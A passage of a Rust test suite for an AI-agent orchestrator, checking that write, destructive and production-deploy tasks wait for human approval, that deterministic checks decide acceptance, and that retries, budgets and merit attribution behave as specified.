        let plane = Plane { settings: &h.settings, pt: &h.pt, lanes: Lanes::new(), busy: Cell::new(false), paused: Cell::new(false), run: Box::new(answer("MAX_RETRIES is 3")) };
        let mut night = NightMinistry::new(60.0);
        plane.busy.set(true);
        assert!(night.tick(&plane, &h.conn).unwrap().is_none());
        plane.busy.set(false);
        plane.paused.set(true);
        assert!(night.tick(&plane, &h.conn).unwrap().is_none());
        plane.paused.set(false);
        let out = night.tick(&plane, &h.conn).unwrap().unwrap();
        assert!(!out["job"]["benchmark"].is_null() && out["job"]["passed"].is_boolean(), "{out}");
        let again = night.tick(&plane, &h.conn).unwrap().unwrap();
        assert!(again["job"].get("skipped").is_none()); // no job/token cap: a second tick is not throttled
    }

    #[test]
    fn tuning_needs_evidence() {
        let h = h();
        assert!(improve::tune(&h.conn).unwrap().is_empty());
        assert_eq!(h.count("SELECT count(*) FROM improvements"), 0);
    }

    fn editor(write: Option<&'static str>) -> impl Fn(&RunSpec) -> Result<Captured, RunError> {
        move |s| {
            if let Some(w) = write {
                std::fs::write(s.cwd.join("mathx.py"), w).unwrap();
            }
            claude(&json!({"STATUS": "DONE", "RESULT": "done"}))
        }
    }

    #[test]
    fn mutating_benchmark_is_judged_by_the_check() {
        let h = h();
        h.agent("claude:default@haiku");
        let run = |w| benchmarks::run(&h.conn, &h.settings, "claude:default@haiku", "mut-03", Some(&editor(w))).unwrap();
        let ok = run(Some("def add(a, b):\n    return a + b\n"));
        let wrong = run(Some("def add(a, b):\n    return a - b\n"));
        let nothing = run(None);
        assert!(ok["passed"] == true && wrong["passed"] == false && nothing["passed"] == false, "{ok} {wrong} {nothing}");
        assert_eq!(wrong["failure_type"], "MODEL");
        assert!(["MODEL", "VERIFICATION"].contains(&nothing["failure_type"].as_str().unwrap()));
        assert!(!benchmarks::fixture_repo(&h.settings.home).unwrap().join("mathx.py").exists()); // fixture never mutated
    }
}

/// A reply shaped like the real `claude -p` JSON (cost, usage, denials) for the spine scenarios.
pub(crate) fn claude_full(result: &str) -> Result<Captured, RunError> {
    let out = json!({"type": "result", "is_error": false, "result": result, "total_cost_usd": 0.01, "num_turns": 1,
                     "usage": {"input_tokens": 100, "cache_creation_input_tokens": 0, "cache_read_input_tokens": 0, "output_tokens": 20}, "permission_denials": []});
    Ok(Captured { code: 0, stdout: out.to_string(), stderr: String::new() })
}

/// tests/test_spine.claude_runner
pub(crate) fn spine_runner(status: &'static str, writes: &'static [(&'static str, &'static str)], raw: Option<&'static str>)
    -> impl Fn(&RunSpec) -> Result<Captured, RunError> + Send + Sync {
    move |s| {
        for (name, content) in writes {
            std::fs::write(s.cwd.join(name), content).unwrap();
        }
        let result = raw.map(String::from).unwrap_or_else(|| json!({"STATUS": status, "RESULT": "app.py prints hi", "EVIDENCE": ["app.py:1"], "CONFIDENCE": 0.9}).to_string());
        claude_full(&result)
    }
}

pub(crate) const GREET: &[(&str, &str)] = &[("app.py", "def greet():\n    return 'hi'\n")];

pub(crate) fn transitions(conn: &Connection, mission_id: &str) -> Vec<String> {
    conn.prepare("SELECT payload FROM events WHERE mission_id=? AND kind='mission.transition' ORDER BY ts").unwrap()
        .query_map([mission_id], |r| r.get::<_, String>(0)).unwrap()
        .map(|p| serde_json::from_str::<Value>(&p.unwrap()).unwrap()["to"].as_str().unwrap().to_string()).collect()
}

pub(crate) fn dims(conn: &Connection, run_id: &str) -> (Option<String>, Option<String>, Option<i64>, Option<String>) {
    conn.query_row("SELECT execution_status, verification_status, accepted, acceptance_source FROM runs WHERE run_id=?", [run_id],
                   |r| Ok((r.get(0)?, r.get(1)?, r.get(2)?, r.get(3)?))).unwrap()
}

mod spine_tests {
    use super::*;
    use crate::{orchestrator, router};

    fn go(h: &H, text: &str, proj: &Path, run: &crate::orchestrator::SyncRunner, o: Opts) -> Outcome {
        h.run(text, proj, &o, run)
    }
    fn merit_n(h: &H, agent: &str, bucket: &str) -> i64 {
        router::merit(&h.conn, &h.pt, agent, bucket).unwrap().2
    }
    fn bucket(out: &Outcome) -> String {
        out.fingerprint["bucket"].as_str().unwrap().to_string()
    }
    fn setup() -> (H, PathBuf) {
        let h = h();
        h.agent("claude:default@haiku");
        let proj = h.repo("proj");
        (h, proj)
    }
    fn some(v: &[&str]) -> Vec<String> {
        strs(v)
    }

    #[test]
    fn spine_end_to_end_with_fakes() {
        let (h, proj) = setup();
        let out = go(&h, "summarize app.py", &proj, &spine_runner("DONE", &[], None), Opts { verify_cmds: some(&["test -f app.py"]), ..Default::default() });
        assert!(out.state == "ARCHIVED" && out.accepted == Some(true) && out.agent_id.as_deref() == Some("claude:default@haiku"), "{}", out.message);
        assert_eq!(out.result.as_deref(), Some("app.py prints hi"));
        assert_eq!(transitions(&h.conn, &out.mission_id), ["CLASSIFIED", "PLANNED", "BUDGETED", "READY", "RUNNING", "VERIFYING", "ACCEPTED", "LEARNING", "ARCHIVED"]);
        let rid = out.run_id.clone().unwrap();
        let ev: (String, i64, i64) = h.conn.query_row("SELECT evaluator_type, passed, counts_for_merit FROM evaluations WHERE run_id=?", [&rid], |r| Ok((r.get(0)?, r.get(1)?, r.get(2)?))).unwrap();
        assert_eq!(ev, ("deterministic".into(), 1, 1));
        let (cost, workdir): (String, String) = h.conn.query_row("SELECT cost, workdir FROM runs WHERE run_id=?", [&rid], |r| Ok((r.get(0)?, r.get(1)?))).unwrap();
        let cost: Value = serde_json::from_str(&cost).unwrap();
        assert!(cost["total_tokens"] == 120 && cost["input_fresh_tokens"] == 100 && cost["output_tokens"] == 20 && cost["telemetry"] == "usage/2", "{cost}");
        assert!(cost["monetary_known_usd"].is_null() && cost["monetary_estimated_usd"] == 0.01);
        assert_eq!(workdir, proj.canonicalize().unwrap().to_string_lossy()); // read-only + runtime-enforced -> native, no worktree
        let why = orchestrator::explain(&h.conn, &rid).unwrap();
        assert!(why.contains("claude:default@haiku") && why.contains("accepted"), "{why}");
    }

    #[test]
    fn write_goes_to_branch_not_project_tree() {
        let (h, proj) = setup();
        let out = go(&h, "add a greeting function to app.py", &proj, &spine_runner("DONE", GREET, None),
                     Opts { allow_write: true, verify_cmds: some(&["grep -q greet app.py"]), ..Default::default() });
        let rid = out.run_id.clone().unwrap();
        assert!(out.state == "ARCHIVED" && out.branch.as_deref() == Some(&format!("intentocracy/{rid}")), "{}", out.message);
        assert_eq!(std::fs::read_to_string(proj.join("app.py")).unwrap(), "print('hi')\n");
        assert!(git_out(&proj, &["show", &format!("{}:app.py", out.branch.unwrap())]).contains("greet"));
        assert!(!h.settings.worktrees().join(&rid).exists());
    }

    #[test]
    fn mutating_intent_needs_write_grant() {
        let (h, proj) = setup();
        let calls = std::sync::atomic::AtomicUsize::new(0);
        let inner = spine_runner("DONE", &[], None);
        let run = |s: &RunSpec| {
            calls.fetch_add(1, std::sync::atomic::Ordering::SeqCst);
            inner(s)
        };
        let out = go(&h, "fix the bug in app.py", &proj, &run, Opts::default());
        assert!(out.state == "BLOCKED" && out.message.contains("--allow-write") && calls.load(std::sync::atomic::Ordering::SeqCst) == 0);
    }

    #[test]
    fn high_risk_requires_approval() {
        let (h, proj) = setup();
        let r = spine_runner("DONE", &[], None);
        let ro = || Opts { read_only: true, ..Default::default() };
        let out = go(&h, "wipe the cache directory in app.py", &proj, &r, ro());
        assert!(out.state == "BLOCKED" && out.message.contains("--approve"), "{}", out.message); // critical = destructive: needs the Sovereign
        let out = go(&h, "deploy app.py to production", &proj, &r, ro());
        assert!(out.state == "BLOCKED" && out.message.contains("privileged capabilities"), "{}", out.message); // high risk alone is not a gate
    }

    #[test]
    fn environment_failure_does_not_punish() {
        let (h, proj) = setup();
        let broken = |_: &RunSpec| Ok(Captured { code: 1, stdout: json!({"is_error": true, "result": "rate limit exceeded (429)"}).to_string(), stderr: String::new() });
        let out = go(&h, "summarize app.py", &proj, &broken, Opts::default());
        assert!(out.state == "FAILED" && out.failure_type.as_deref() == Some("ENVIRONMENT"), "{} {:?}", out.message, out.failure_type);
        assert_eq!(merit_n(&h, "claude:default@haiku", &bucket(&out)), 0);
    }

    #[test]
    fn insufficient_evidence_not_failure() {
        let (h, proj) = setup();
        let out = go(&h, "summarize app.py", &proj, &spine_runner("INSUFFICIENT_EVIDENCE", &[], None), Opts::default());
        assert!(out.failure_type.is_none() && out.accepted == Some(false));
        assert_eq!(merit_n(&h, "claude:default@haiku", &bucket(&out)), 0);
    }

    #[test]
    fn contract_ignored_is_model_failure() {
        let (h, proj) = setup();
        let out = go(&h, "summarize app.py", &proj, &spine_runner("DONE", &[], Some("Sure! It prints hi.")), Opts::default());
        assert_eq!(out.failure_type.as_deref(), Some("MODEL"));
        // no deterministic evidence: recorded (and remembered by the breaker) but reputation does not move
        assert_eq!(merit_n(&h, "claude:default@haiku", &bucket(&out)), 0);
    }

    #[test]
    fn read_only_failing_check_is_not_the_agents_fault() {
        let (h, proj) = setup();
        let out = go(&h, "summarize app.py", &proj, &spine_runner("DONE", &[], None), Opts { verify_cmds: some(&["grep -q nonexistent app.py"]), ..Default::default() });
        assert_eq!(out.failure_type.as_deref(), Some("VERIFICATION"));
        assert_eq!(merit_n(&h, "claude:default@haiku", &bucket(&out)), 0);
    }

    #[test]
    fn passing_authoritative_checks_override_self_reported_failure() {
        let (h, proj) = setup();
        let out = go(&h, "add a greeting function to app.py", &proj, &spine_runner("FAILED", GREET, None),
                     Opts { allow_write: true, verify_cmds: some(&["grep -q greet app.py"]), max_attempts: Some(1), ..Default::default() });
        assert!(out.state == "ARCHIVED" && out.accepted == Some(true), "{} {:?}", out.message, out.failure_type);
        assert_eq!((out.executor_report.as_deref(), out.acceptance_state.as_deref()), (Some("FAILED"), Some("accepted")));
        assert_eq!(dims(&h.conn, out.run_id.as_ref().unwrap()), (Some("completed".into()), Some("passed".into()), Some(1), Some("deterministic".into()))); // evidence, not the report, decided
    }

    #[test]
    fn incomplete_execution_never_auto_accepted() {
        let (h, proj) = setup();
        let out = go(&h, "add a greeting function to app.py", &proj, &spine_runner("DONE", GREET, Some("I changed it.")),
                     Opts { allow_write: true, verify_cmds: some(&["grep -q greet app.py"]), max_attempts: Some(1), ..Default::default() });
        // a reply parse failure is not a task failure: the machine-verifiable contract fully passed, so no retry
        assert!(out.accepted == Some(true) && out.state == "ARCHIVED" && out.failure_type.is_none() && out.attempts.len() == 1, "{} {:?}", out.message, out.failure_type);
        assert_eq!(dims(&h.conn, out.run_id.as_ref().unwrap()), (Some("unparsed".into()), Some("passed".into()), Some(1), Some("deterministic".into())));
        assert!(h.count("SELECT count(*) FROM events WHERE kind='executor_report_conflict'") >= 1);
        assert_eq!(h.count("SELECT count(*) FROM runs WHERE accepted IS NULL"), 0);
    }

    #[test]
    fn clean_completion_auto_accepted_deterministically() {
        let (h, proj) = setup();
        let out = go(&h, "add a greeting function to app.py", &proj, &spine_runner("DONE", GREET, None), Opts { allow_write: true, verify_cmds: some(&["grep -q greet app.py"]), ..Default::default() });
        assert_eq!(dims(&h.conn, out.run_id.as_ref().unwrap()), (Some("completed".into()), Some("passed".into()), Some(1), Some("deterministic".into())));
    }

    #[test]
    fn honest_uncertainty_with_failing_checks_not_punished() {
        let (h, proj) = setup();
        let out = go(&h, "add a greeting function to app.py", &proj, &spine_runner("INSUFFICIENT_EVIDENCE", &[], None),
                     Opts { allow_write: true, verify_cmds: some(&["grep -q greet app.py"]), ..Default::default() });
        assert!(out.failure_type.is_none() && out.accepted == Some(false), "{:?}", out.failure_type);
        assert_eq!(merit_n(&h, "claude:default@haiku", &bucket(&out)), 0);
    }

    #[test]
    fn human_verdict_updates_merit_and_is_recorded_once() {
        let (h, proj) = setup();
        let out = go(&h, "rework the onboarding copy wording", &proj, &spine_runner("DONE", &[], None), Opts { read_only: true, ..Default::default() });
        assert!(out.state == "VERIFYING" && out.accepted.is_none(), "{} {:?}", out.state, out.accepted); // medium risk, no deterministic check
        let rid = out.run_id.clone().unwrap();
        assert_eq!(orchestrator::human_verdict(&h.conn, &h.pt, &rid, true, "looks right", "MODEL", None).unwrap(), "ARCHIVED");
        assert_eq!(merit_n(&h, "claude:default@haiku", &bucket(&out)), 1);
        let cost: String = h.conn.query_row("SELECT cost FROM runs WHERE run_id=?", [&rid], |r| r.get(0)).unwrap();
        assert_eq!(serde_json::from_str::<Value>(&cost).unwrap()["human_attention"], 1);
        assert!(matches!(orchestrator::human_verdict(&h.conn, &h.pt, &rid, true, "", "MODEL", None), Err(crate::error::Error::Value(_))));
        assert_eq!(merit_n(&h, "claude:default@haiku", &bucket(&out)), 1);
    }

    #[test]
    fn identical_failure_breaker_quarantines() {
        let (h, proj) = setup();
        let bad = spine_runner("DONE", &[], Some("no contract"));
        for _ in 0..2 {
            let o = go(&h, "summarize app.py", &proj, &bad, Opts { max_attempts: Some(1), ..Default::default() });
            assert_eq!(o.failure_type.as_deref(), Some("MODEL"));
        }
        assert_eq!(go(&h, "summarize app.py", &proj, &bad, Opts::default()).state, "QUARANTINED");
    }

    #[test]
    fn unenforcing_agent_isolated_and_caught_writing() {
        let h = h();
        let proj = h.repo("proj");
        let t = db::now();
        h.conn.execute("INSERT INTO agents(agent_id, adapter, display_name, enforces, unfiltered, healthy, status, status_reason, last_seen, created_at)
                        VALUES ('agy:default@default','agy','agy','[]',0,1,'healthy','test',?,?)", [&t, &t]).unwrap();
        let run = |s: &RunSpec| {
            std::fs::write(s.cwd.join("junk.txt"), "x").unwrap();
            Ok(Captured { code: 0, stdout: json!({"status": "SUCCESS", "response": r#"{"STATUS": "DONE", "RESULT": "r"}"#,
                                                  "usage": {"input_tokens": 1, "cache_creation_input_tokens": 0, "cache_read_input_tokens": 0, "output_tokens": 1}}).to_string(), stderr: String::new() })
        };
        let out = go(&h, "summarize app.py", &proj, &run, Opts::default());
        assert_eq!(out.failure_type.as_deref(), Some("PERMISSION"), "{}", out.message);
        assert!(!proj.join("junk.txt").exists());
    }

    #[test]
    fn no_agents_blocks() {
        let h = h();
        let proj = h.repo("proj");
        let out = go(&h, "summarize app.py", &proj, &spine_runner("DONE", &[], None), Opts::default());
        assert!(out.state == "BLOCKED" && out.message.contains("no eligible agent"), "{}", out.message);
    }

    #[test]
    fn provider_failure_removes_agent_from_routing_without_touching_merit() {
        for (err, status) in [("Fable 5.1 requires usage credits", "quota_unavailable"), ("The model is not supported for this account", "unsupported")] {
            let (h, proj) = setup();
            let broken = |_: &RunSpec| Ok(Captured { code: 1, stdout: json!({"is_error": true, "result": err}).to_string(), stderr: String::new() });
            let out = go(&h, "summarize app.py", &proj, &broken, Opts::default());
            assert_eq!(out.failure_type.as_deref(), Some("ENVIRONMENT"), "{err}: {}", out.message);
            let st: String = h.conn.query_row("SELECT status FROM agents WHERE agent_id='claude:default@haiku'", [], |r| r.get(0)).unwrap();
            assert_eq!(st, status);
            assert_eq!(merit_n(&h, "claude:default@haiku", &bucket(&out)), 0);
            assert_eq!(go(&h, "summarize app.py", &proj, &spine_runner("DONE", &[], None), Opts::default()).state, "BLOCKED"); // no eligible agent left
        }
    }
}

mod governance_tests {
    use super::*;
    use crate::testutil::verified_run;
    use crate::{classify, router, verify};
    use std::sync::{Arc, Mutex};

    const BAD: &str = "pass\n";
    const GOOD: &str = "def greet():\n    return 'hi'\n";
    const CHECK: &str = "grep -q greet app.py";
    const TEXT: &str = "add a greeting function to app.py";
    type Calls = Arc<Mutex<Vec<String>>>;

    /// Each call writes the next version of app.py (the last one repeats) and reports DONE: only the check decides.
    fn seq_runner(versions: &'static [&'static str], calls: Calls) -> impl Fn(&RunSpec) -> Result<Captured, RunError> + Send + Sync {
        let n = Mutex::new(0usize);
        move |s| {
            calls.lock().unwrap().push(s.cmd.join(" "));
            let mut i = n.lock().unwrap();
            std::fs::write(s.cwd.join("app.py"), versions[(*i).min(versions.len() - 1)]).unwrap();
            *i += 1;
            spine_runner("DONE", &[], None)(s)
        }
    }

    fn calls() -> Calls {
        Arc::new(Mutex::new(vec![]))
    }

    fn base() -> Opts {
        Opts { allow_write: true, verify_cmds: strs(&[CHECK]), ..Default::default() }
    }

    fn setup() -> (H, PathBuf) {
        let h = h();
        h.agent("claude:default@haiku");
        let p = h.repo("proj");
        (h, p)
    }

    fn go(h: &H, proj: &Path, run: &crate::orchestrator::SyncRunner, text: &str, o: Opts) -> Outcome {
        h.run(text, proj, &o, run)
    }

    fn kinds(h: &H) -> Vec<String> {
        h.conn.prepare("SELECT kind FROM events ORDER BY ts").unwrap().query_map([], |r| r.get(0)).unwrap().map(|r| r.unwrap()).collect()
    }

    fn gates(h: &H) -> Vec<String> {
        h.conn.prepare("SELECT payload FROM events WHERE kind='gate.raised'").unwrap().query_map([], |r| r.get::<_, String>(0)).unwrap()
            .map(|p| serde_json::from_str::<Value>(&p.unwrap()).unwrap()["gate"].as_str().unwrap().to_string()).collect()
    }

    fn no_sovereign_prompt(h: &H) {
        assert!(!kinds(h).contains(&"gate.raised".to_string()));
        assert_eq!(h.count("SELECT count(*) FROM missions WHERE state='BLOCKED'"), 0);
        assert_eq!(h.count("SELECT count(*) FROM runs WHERE accepted IS NULL AND mode='primary'"), 0);
    }

    fn merit_n(h: &H, agent: &str, bucket: &str) -> i64 {
        router::merit(&h.conn, &h.pt, agent, bucket).unwrap().2
    }

    #[test]
    fn verification_failure_rejects_and_retries_without_the_sovereign() {
        let (h, proj) = setup();
        let c = calls();
        let out = go(&h, &proj, &seq_runner(&[BAD, GOOD], c.clone()), TEXT, base());
        let c = c.lock().unwrap().clone();
        assert!(out.state == "ARCHIVED" && out.accepted == Some(true) && out.attempt == 2 && c.len() == 2, "{} {}", out.state, out.message);
        let first: (i64, String, String) = h.conn.query_row("SELECT accepted, acceptance_source, failure_type FROM runs WHERE run_id=?",
                                                            [out.attempts[0]["run_id"].as_str().unwrap()], |r| Ok((r.get(0)?, r.get(1)?, r.get(2)?))).unwrap();
        assert_eq!(first, (0, "deterministic".into(), "MODEL".into()));
        let k = kinds(&h);
        assert!(k.contains(&"run.autonomous_reject".into()) && k.contains(&"retry.scheduled".into()));
        // the next attempt gets facts from verification, and the mission itself is unchanged
        assert!(c[1].contains("PRIOR ATTEMPT WAS NOT ACCEPTED") && c[1].contains(CHECK) && !c[0].contains("PRIOR ATTEMPT"));
        let parent: String = h.conn.query_row("SELECT parent_mission_id FROM missions WHERE mission_id=?", [&out.mission_id], |r| r.get(0)).unwrap();
        assert_eq!(parent, out.attempts[0]["mission_id"].as_str().unwrap());
        no_sovereign_prompt(&h);
    }

    #[test]
    fn verified_success_is_accepted_and_never_retried() {
        let (h, proj) = setup();
        let c = calls();
        let out = go(&h, &proj, &seq_runner(&[GOOD], c.clone()), TEXT, base());
        assert!(out.state == "ARCHIVED" && out.accepted == Some(true) && c.lock().unwrap().len() == 1 && out.attempts.len() == 1);
        assert!(!kinds(&h).contains(&"retry.scheduled".into()));
        no_sovereign_prompt(&h);
    }

    #[test]
    fn identical_failure_ends_as_bounded_failure_not_a_gate() {
        let (h, proj) = setup();
        let out = go(&h, &proj, &seq_runner(&[BAD], calls()), TEXT, base());
        assert!(out.state == "FAILED" && out.accepted == Some(false) && out.message.contains("no progress"), "{}", out.message);
        assert!(out.attempts.len() == 2 && kinds(&h).contains(&"retry.stopped".into()));
        no_sovereign_prompt(&h);
    }

    #[test]
    fn retry_limit_and_budget_are_bounded_failures() {
        let (h, proj) = setup();
        db::set_config(&h.conn, "retry.max_attempts", &json!(1), "test", "active").unwrap();
        let out = go(&h, &proj, &seq_runner(&[BAD, GOOD], calls()), TEXT, base());
        assert!(out.state == "FAILED" && out.message.contains("retry limit") && out.attempts.len() == 1, "{}", out.message);
        no_sovereign_prompt(&h);
    }

    #[test]
    fn token_budget_stops_the_chain() {
        let (h, proj) = setup();
        db::set_config(&h.conn, "budget.daily_tokens", &json!(1), "test", "active").unwrap();
        let out = go(&h, &proj, &seq_runner(&[BAD, GOOD], calls()), TEXT, base());
        assert!(out.state == "FAILED" && out.message.contains("budget exhausted"), "{}", out.message);
        assert_eq!(h.count("SELECT count(*) FROM runs"), 1);
        no_sovereign_prompt(&h);
    }

    #[test]
    fn real_human_authority_gate_pauses_and_asks() {
        for (text, o, gate) in [("fix the bug in app.py", Opts { allow_write: false, ..Default::default() }, "write_authority"),
                                ("wipe the cache directory in app.py", Opts { read_only: true, ..Default::default() }, "risk_approval"),
                                ("deploy app.py to production", Opts { read_only: true, ..Default::default() }, "privileged_capability")] {
            let (h, proj) = setup();
            let c = calls();
            let out = go(&h, &proj, &seq_runner(&[GOOD], c.clone()), text, o);
            assert!(out.state == "BLOCKED" && c.lock().unwrap().is_empty(), "{text}: {}", out.message);
            assert_eq!(gates(&h), [gate]);
        }
    }

    #[test]
    fn unverifiable_acceptance_is_a_named_gate() {
        let (h, proj) = setup();
        let out = go(&h, &proj, &spine_runner("DONE", &[], None), "rework the onboarding copy wording", Opts { read_only: true, ..Default::default() });
        assert!(out.state == "VERIFYING" && out.accepted.is_none());
        assert_eq!(gates(&h), ["acceptance_authority"]);
    }

    #[test]
    fn failure_is_attributed_before_routing_evidence_changes() {
        let (h, proj) = setup();
        let out = go(&h, &proj, &seq_runner(&[BAD, GOOD], calls()), TEXT, base());
        let (first, second) = (out.attempts[0]["run_id"].as_str().unwrap().to_string(), out.run_id.clone().unwrap());
        let ev: (String, i64, String) = h.conn.query_row("SELECT failure_type, counts_for_merit, created_at FROM evaluations WHERE run_id=? AND passed=0", [&first],
                                                         |r| Ok((r.get(0)?, r.get(1)?, r.get(2)?))).unwrap();
        assert!(ev.0 == "MODEL" && ev.1 == 1); // a verified model failure earns merit evidence
        assert_eq!(h.conn.query_row("SELECT count(*) FROM failures WHERE run_id=? AND failure_type='MODEL'", [&first], |r| r.get::<_, i64>(0)).unwrap(), 1);
        let later: String = h.conn.query_row("SELECT rd.created_at FROM routing_decisions rd JOIN runs r ON rd.routing_id=json_extract(r.metadata, '$.routing_id') WHERE r.run_id=?",
                                             [&second], |r| r.get(0)).unwrap();
        assert!(ev.2 <= later); // the second routing decision already sees the attributed failure
    }

    #[test]
    fn provider_failure_is_not_a_competence_penalty_and_reroutes() {
        let h = h();
        h.agent("claude:default@haiku");
        h.agent("claude:default@sonnet");
        let proj = h.repo("proj");
        let seen = std::sync::atomic::AtomicUsize::new(0);
        let good = seq_runner(&[GOOD], calls());
        let run = |s: &RunSpec| {
            if seen.fetch_add(1, std::sync::atomic::Ordering::SeqCst) == 0 {
                return Ok(Captured { code: 1, stdout: json!({"is_error": true, "result": "overloaded (529)"}).to_string(), stderr: String::new() });
            }
            good(s)
        };
        let out = go(&h, &proj, &run, TEXT, base());
        assert!(out.state == "ARCHIVED" && out.attempts[0]["failure_type"] == "ENVIRONMENT", "{} {:?}", out.message, out.attempts);
        assert_ne!(out.attempts[0]["agent_id"].as_str(), out.agent_id.as_deref()); // the parked agent is gone; routing moved on
        assert_eq!(merit_n(&h, out.attempts[0]["agent_id"].as_str().unwrap(), out.fingerprint["bucket"].as_str().unwrap()), 0);
    }

    #[test]
    fn predicted_acceptance_cannot_accept_a_failed_verification() {
        let (h, proj) = setup();
        let bucket = classify::classify(&h.conn, TEXT, None, None).unwrap().bucket;
        for _ in 0..12 {
            verified_run(&h.conn, "claude:default@haiku", &bucket, true, None, 1, None); // a glowing track record: routing p_accept is high
        }
        let out = go(&h, &proj, &seq_runner(&[BAD], calls()), TEXT, Opts { max_attempts: Some(1), ..base() });
        let p: f64 = regex::Regex::new(r"p_accept ([0-9.]+)").unwrap().captures(out.rationale.as_deref().unwrap()).unwrap()[1].parse().unwrap();
        assert!(p > 0.75, "{p}");
        assert!(out.accepted == Some(false) && out.state == "FAILED");
        // acceptance() has no routing input at all, and a failed check is never accepted
        assert_eq!(verify::acceptance("completed", "failed", Some("MODEL"), Some("DONE"), true, false), (Some(false), Some("deterministic")));
    }

    #[test]
    fn previously_approved_authority_is_not_requested_again() {
        let (h, proj) = setup();
        let out = go(&h, &proj, &seq_runner(&[BAD, GOOD], calls()), "add a greeting function to app.py for the prod environment", Opts { approve: true, ..base() });
        assert!(out.state == "ARCHIVED" && out.attempt == 2, "{} {}", out.state, out.message);
        assert_eq!(out.fingerprint["risk"], "high"); // the gate applied, was approved once, and was not asked again
        no_sovereign_prompt(&h);
    }

    #[test]
    fn a_non_gate_stop_inside_a_retry_never_becomes_an_approval() {
        // The retry cannot start (the only agent was parked): the real attempt's result stands, nothing is BLOCKED.
        let (h, proj) = setup();
        let down = |_: &RunSpec| Ok(Captured { code: 1, stdout: json!({"is_error": true, "result": "requires usage credits"}).to_string(), stderr: String::new() });
        let out = go(&h, &proj, &down, TEXT, base());
        assert!(out.state == "FAILED" && out.failure_type.as_deref() == Some("ENVIRONMENT") && out.message.contains("retry not possible"), "{} {:?}", out.message, out.failure_type);
        no_sovereign_prompt(&h);
    }

    #[test]
    fn failed_acceptance_check_is_a_retriable_artifact_rejection() {
        let h = h();
        h.agent("claude:default@haiku");
        h.agent("claude:default@sonnet");
        let proj = h.repo("proj");
        let c = calls();
        let out = go(&h, &proj, &seq_runner(&[BAD, GOOD], c.clone()), TEXT, base());
        let first = &out.attempts[0];
        assert!(out.accepted == Some(true) && c.lock().unwrap().len() == 2); // execution succeeded, checks failed -> reject -> retry -> accepted
        assert_eq!(first["failure_type"], "MODEL"); // an artifact that failed its check is not a VERIFICATION failure
        assert_eq!(h.conn.query_row("SELECT accepted FROM runs WHERE run_id=?", [first["run_id"].as_str().unwrap()], |r| r.get::<_, i64>(0)).unwrap(), 0);
        no_sovereign_prompt(&h);
    }

    #[test]
    fn broken_verifier_is_attributed_to_verification_not_the_executor() {
        let (h, proj) = setup();
        let out = go(&h, &proj, &seq_runner(&[GOOD], calls()), TEXT, Opts { verify_cmds: strs(&["definitely-not-a-command-xyz"]), ..base() });
        assert!(out.failure_type.as_deref() == Some("VERIFICATION") && out.state == "FAILED" && out.attempts.len() == 1, "{:?} {}", out.failure_type, out.state); // not retried
        assert_eq!(merit_n(&h, "claude:default@haiku", out.fingerprint["bucket"].as_str().unwrap()), 0);
        no_sovereign_prompt(&h);
    }

    // --- acceptance_authority is the last resort ----------------------------------------------------------------------
    /// Executor replies come from claude; a prompt carrying UNDER INDEPENDENT REVIEW gets the next verdict.
    fn review_runner(verdicts: &'static [&'static str], exec_raw: Option<&'static str>, calls: Calls) -> impl Fn(&RunSpec) -> Result<Captured, RunError> + Send + Sync {
        let n = Mutex::new(0usize);
        move |s| {
            let text = s.cmd.join(" ");
            if text.contains("UNDER INDEPENDENT REVIEW") {
                calls.lock().unwrap().push("review".into());
                let mut i = n.lock().unwrap();
                let v = verdicts[(*i).min(verdicts.len() - 1)];
                *i += 1;
                return claude_full(&format!(r#"{{"STATUS": "DONE", "RESULT": "{v}", "EVIDENCE": ["app.py:1"], "CONFIDENCE": 0.8}}"#));
            }
            calls.lock().unwrap().push("exec".into());
            spine_runner("DONE", &[], exec_raw)(s)
        }
    }

    fn medium() -> Opts {
        Opts { read_only: true, ..Default::default() }
    }
    const MEDIUM: &str = "rework the onboarding copy wording";

    fn two_agents(h: &H) {
        h.agent("claude:default@haiku");
        h.agent("claude:default@sonnet");
    }

    #[test]
    fn medium_work_without_a_check_is_verified_independently_not_sent_to_the_sovereign() {
        let h = h();
        two_agents(&h);
        let proj = h.repo("proj");
        let c = calls();
        let out = go(&h, &proj, &review_runner(&["ACCEPT: copy matches the brief"], None, c.clone()), MEDIUM, medium());
        assert!(out.state == "ARCHIVED" && out.accepted == Some(true) && *c.lock().unwrap() == ["exec", "review"], "{} {:?}", out.message, c.lock().unwrap());
        let row: (String, String) = h.conn.query_row("SELECT acceptance_source, agent_id FROM runs WHERE run_id=?", [out.run_id.as_ref().unwrap()], |r| Ok((r.get(0)?, r.get(1)?))).unwrap();
        assert_eq!(row.0, "independent_verifier");
        let rv: String = h.conn.query_row("SELECT agent_id FROM runs WHERE mode='verification'", [], |r| r.get(0)).unwrap();
        assert_ne!(rv, row.1); // a different agent reviewed it
        no_sovereign_prompt(&h);
    }

    #[test]
    fn independent_rejection_is_autonomous_retry_without_merit_penalty() {
        let h = h();
        two_agents(&h);
        let proj = h.repo("proj");
        let c = calls();
        let out = go(&h, &proj, &review_runner(&["REJECT: tone is off", "ACCEPT: fixed"], None, c.clone()), MEDIUM, medium());
        assert!(out.state == "ARCHIVED" && *c.lock().unwrap() == ["exec", "review", "exec", "review"], "{} {:?}", out.message, c.lock().unwrap());
        assert_eq!(out.attempts[0]["failure_type"], "MODEL");
        assert_eq!(h.count("SELECT count(*) FROM evaluations WHERE counts_for_merit=1 AND passed=0"), 0);
        no_sovereign_prompt(&h);
    }

    #[test]
    fn ungrounded_evidence_is_rejected_before_any_review() {
        let h = h();
        two_agents(&h);
        let proj = h.repo("proj");
        let c = calls();
        let raw = r#"{"STATUS": "DONE", "RESULT": "done", "EVIDENCE": ["missing_file.py:3"], "CONFIDENCE": 0.9}"#;
        let out = go(&h, &proj, &review_runner(&["ACCEPT: ok"], Some(raw), c.clone()), MEDIUM, Opts { max_attempts: Some(1), ..medium() });
        assert!(out.accepted == Some(false) && out.failure_type.as_deref() == Some("MODEL") && !c.lock().unwrap().contains(&"review".into()), "{:?} {}", out.failure_type, out.message);
        assert!(out.evidence["unmet"].to_string().contains("does not resolve"));
    }

    #[test]
    fn high_risk_work_is_never_accepted_on_model_evidence() {
        let h = h();
        two_agents(&h);
        let proj = h.repo("proj");
        let c = calls();
        let out = go(&h, &proj, &review_runner(&["ACCEPT: ok"], None, c.clone()), "summarize app.py for the prod environment", medium());
        assert!(out.fingerprint["risk"] == "high" && out.state == "VERIFYING" && out.accepted.is_none(), "{} {}", out.state, out.fingerprint);
        assert_eq!(*c.lock().unwrap(), ["exec"]); // no model reviewer can accept high-risk work; the gate is named
